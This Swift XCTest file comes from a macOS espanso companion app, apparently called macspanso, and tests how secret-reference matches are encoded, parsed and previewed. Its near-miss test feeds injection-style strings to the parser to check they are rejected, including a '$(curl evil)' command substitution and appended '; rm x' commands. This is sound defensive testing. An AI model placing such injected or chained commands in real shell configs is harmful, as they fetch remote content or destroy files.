// macspansoTests/SecretReferenceTests.swift
import XCTest
@testable import macspanso

final class SecretReferenceTests: XCTestCase {
    private let u = UUID(uuidString: "0F8FAD5B-D9CB-469F-A165-70867728950E")!

    private func yaml(replace: String = "{{macspanso_secret}}", varName: String = "macspanso_secret",
                      type: String = "shell", cmd: String, extraVar: Bool = false) -> String {
        var s = """
        matches:
          - trigger: ":pw"
            replace: "\(replace)"
            vars:
              - name: \(varName)
                type: \(type)
                params:
                  cmd: '\(cmd)'

        """
        if extraVar {
            s += "      - name: other\n        type: echo\n        params:\n          echo: hi\n"
        }
        return s
    }

    private func secretID(_ y: String) throws -> UUID? {
        try YAMLSerializer.decode(yaml: y).first?.secretID
    }

    func testRoundTripMakeSecretIsRecognised() throws {
        let m = SecretReference.makeSecret(EspansoMatch(trigger: ":pw", replace: "x"), id: u)
        XCTAssertEqual(m.secretID, u)
        XCTAssertTrue(m.isSecret)
        let text = try YAMLSerializer.encode([m])
        XCTAssertEqual(try YAMLSerializer.decode(yaml: text).first?.secretID, u)
    }

    func testCommandSilencesAMissingHelper() {
        XCTAssertEqual(SecretReference.command(for: u),
                       "\"$HOME/Library/Application Support/macspanso/bin/macspanso-secret\" get "
                       + "0F8FAD5B-D9CB-469F-A165-70867728950E 2>/dev/null || true")
    }

    func testDecodesHandWrittenSecretYAML() throws {
        let id = u.uuidString
        let path = "Library/Application Support/macspanso/bin/macspanso-secret"
        let a = yaml(cmd: "\"$HOME/\(path)\" get \(id) 2>/dev/null || true")
        XCTAssertEqual(try secretID(a), u)
        let b = yaml(cmd: "\"/Users/a/\(path)\" get \(id) 2>/dev/null || true")
        XCTAssertNil(try secretID(b))
        // The pre-release form without the suffix never shipped and is not a secret.
        let old = yaml(cmd: "\"$HOME/\(path)\" get \(id)")
        XCTAssertNil(try secretID(old))
    }

    func testEmittedShapeIsExact() throws {
        let m = SecretReference.makeSecret(EspansoMatch(trigger: ":pw", replace: "x"), id: u)
        XCTAssertEqual(m.replace, "{{macspanso_secret}}")
        XCTAssertEqual(m.extras, ["force_mode": .string("keys")])
        XCTAssertEqual(m.vars?.count, 1)
        let v = try XCTUnwrap(m.vars?.first)
        XCTAssertEqual(v.name, "macspanso_secret")
        XCTAssertEqual(v.type, .shell)
        XCTAssertEqual(v.params, [
            "cmd": .string(SecretReference.command(for: u)),
            "shell": .string("sh"),
            "trim": .bool(false),
        ])
        XCTAssertTrue(v.extras.isEmpty)
        let text = try YAMLSerializer.encode([m])
        XCTAssertFalse(text.contains("debug"))
        XCTAssertTrue(text.contains("get \(u.uuidString) 2>/dev/null || true"))
    }

    func testNearMissesAreNotSecrets() throws {
        let good = SecretReference.command(for: u)
        XCTAssertNotNil(try secretID(yaml(cmd: good)))
        XCTAssertNil(try secretID(yaml(replace: "pw: {{macspanso_secret}}", cmd: good)))
        XCTAssertNil(try secretID(yaml(cmd: good, extraVar: true)))
        XCTAssertNil(try secretID(yaml(type: "script", cmd: good)))
        XCTAssertNil(try secretID(yaml(cmd: "echo macspanso-secret get \(u.uuidString)")))
        XCTAssertNil(try secretID(yaml(cmd: "\"/a/macspanso-secret\" get not-a-uuid")))
        XCTAssertNil(try secretID(yaml(cmd: good + "; rm x")))
        XCTAssertNil(try secretID(yaml(varName: "secret", cmd: good)))
        let canon = good
        let prefix = "\"\(SecretReference.helperPathExpression)\" get "
        XCTAssertNil(try secretID(yaml(cmd: "\"$(curl evil)/macspanso-secret\" get \(u.uuidString)")))
        let suffix = " 2>/dev/null || true"
        XCTAssertNil(try secretID(yaml(cmd: prefix + u.uuidString.lowercased() + suffix)))
        XCTAssertNil(try secretID(yaml(cmd: prefix + " " + u.uuidString + suffix)))
        XCTAssertNil(try secretID(yaml(cmd: canon + "\n")))
        XCTAssertNil(try secretID(yaml(cmd: prefix + u.uuidString)))
        XCTAssertNil(try secretID(yaml(cmd: prefix + u.uuidString + " 2>/dev/null")))
        XCTAssertNil(try secretID(yaml(cmd: prefix + u.uuidString + " || true")))
        XCTAssertNil(try secretID(yaml(cmd: prefix + u.uuidString + suffix + "; rm x")))
        XCTAssertNil(try secretID(yaml(cmd: "\"/a/macspanso-secret get \(u.uuidString)")))
    }

    func testNearMissRoundTripsByteIdentical() throws {
        let src = yaml(cmd: "\"/a/macspanso-secret\" get \(u.uuidString); rm x")
        let ms = try YAMLSerializer.decode(yaml: src)
        XCTAssertEqual(YAMLPatcher.patch(original: src, oldMatches: ms, newMatches: ms), src)
    }

    func testMakeSecretDropsForceClipboard() {
        var plain = EspansoMatch(trigger: ":pw", replace: "x")
        plain.extras["force_clipboard"] = .bool(true)
        plain.extras["search_terms_note"] = .string("kept")
        let s = SecretReference.makeSecret(plain, id: u)
        XCTAssertNil(s.extras["force_clipboard"])
        XCTAssertEqual(s.extras["search_terms_note"], .string("kept"))
        XCTAssertEqual(s.extras["force_mode"], .string("keys"))
        XCTAssertFalse(try YAMLSerializer.encode([s]).contains("force_clipboard"))
    }

    func testMakeSecretDropsPropagateCase() {
        let plain = EspansoMatch(trigger: ":pw", replace: "x", propagateCase: true)
        let s = SecretReference.makeSecret(plain, id: u)
        XCTAssertNil(s.propagateCase)
        XCTAssertFalse(try YAMLSerializer.encode([s]).contains("propagate_case"))
    }

    func testMakePlainRestoresValueAndDropsForceMode() {
        let s = SecretReference.makeSecret(EspansoMatch(trigger: ":pw", replace: "x"), id: u)
        XCTAssertEqual(s.extras["force_mode"], .string("keys"))
        let p = SecretReference.makePlain(s, value: "hunter2")
        XCTAssertEqual(p.replace, "hunter2")
        XCTAssertNil(p.vars)
        XCTAssertNil(p.extras["force_mode"])
        XCTAssertFalse(p.isSecret)
    }

    func testPreviewNeverShowsReference() {
        let s = SecretReference.makeSecret(EspansoMatch(trigger: ":pw", replace: "x"), id: u)
        XCTAssertEqual(s.replacementPreview, "•••••• (secret)")
        XCTAssertEqual(MatchExpander.preview(of: s), "(secret)")
        XCTAssertFalse(s.matches(searchText: "macspanso"))
    }
}
